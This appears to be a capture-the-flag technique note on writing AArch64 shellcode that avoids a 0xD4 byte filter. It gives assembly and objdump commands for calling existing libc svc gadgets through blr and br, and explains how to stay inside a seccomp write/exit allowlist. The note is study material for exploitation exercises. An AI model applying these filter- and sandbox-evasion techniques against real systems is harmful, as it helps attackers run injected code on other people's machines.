# AArch64 Shellcoding Without 0xD4 Bytes

Challenges sometimes filter out the byte 0xD4, which breaks all AArch64 privileged instructions encoded with that high byte.

## Instructions blocked by 0xD4 filter (all have `d4` as most-significant byte in LE)

| Mnemonic | Encoding (LE) |
|----------|---------------|
| `svc #0` | `01 00 00 d4` |
| `hvc #0` | `02 00 00 d4` |
| `smc #0` | `03 00 00 d4` |
| `brk #0` | `00 00 20 d4` |

## Strategy: Use Library Gadgets

Instead of issuing syscalls directly, jump into existing library code that contains `svc` instructions — those bytes are in the binary's text segment, not your shellcode.

### Finding clean write gadgets in the target binary

```bash
# Dump all svc instructions in the binary:
aarch64-linux-gnu-objdump -d binary | grep -B5 "svc"

# Key targets:
# __write_nocancel — simple write wrapper, NO pthread/futex:
#   418780: stp x29,x30,[sp,#-16]!
#   418784: sxtw x0, w0
#   418788: mov x8, #0x40          ; SYS_write
#   41878c: mov x29, sp
#   418790: svc #0x0
#   418794: ...ret
#
# __libc_write — AVOID: calls __pthread_enable_asynccancel → futex SIGSYS
```

### Calling a library write function via blr

```asm
// Load address of __write_nocancel (0x418780) — no 0xD4 in these encodings:
movz x9, #0x8780           // 09 f0 90 d2 ✓
movk x9, #0x0041, lsl #16  // 29 08 a0 f2 ✓

mov x0, #1                 // fd = stdout
mov x1, x_buf              // buffer
mov x2, x_len              // length
blr x9                     // 20 01 3f d6 ✓  (standard call, sets x30=next instr)
```

### Calling exit via a bare svc gadget

Find a bare `svc #0` at a known address:
```bash
aarch64-linux-gnu-objdump -d binary | awk '/svc/{print $1, $2}' | head
# e.g. 0x400364: svc #0x0
```

```asm
movz x27, #0x0364          // load gadget addr into x27
movk x27, #0x0040, lsl #16
mov x0, #0                 // exit code
movz x8, #93               // __NR_exit = 93
br x27                     // jump to bare svc — no 0xD4 in br encoding
```

## Verifying your shellcode is 0xD4-free

```bash
aarch64-linux-gnu-as sc.S -o sc.o
aarch64-linux-gnu-objcopy -O binary --only-section=.text sc.o sc.bin
python3 -c "
d=open('sc.bin','rb').read()
bad=[i for i,b in enumerate(d) if b==0xd4]
print('BAD bytes at:', bad or 'none')
"
```

## Which blr/br encodings are safe

| Instruction | Encoding (LE) |
|-------------|---------------|
| `blr x9`    | `20 01 3f d6` |
| `br  x9`    | `20 01 1f d6` |
| `blr x27`   | `60 03 3f d6` |
| `br  x27`   | `60 03 1f d6` |

The `d6` high byte is safe; only `d4` is filtered.

## Why __write_nocancel instead of __libc_write

Under seccomp `write_stdout` profile, only `write`, `exit`, `rt_sigprocmask`, `rt_sigaction` are allowed. `__libc_write` calls `__pthread_enable_asynccancel` which internally calls `futex` — blocked → SIGSYS. `__write_nocancel` calls `svc` directly with no pthread overhead.
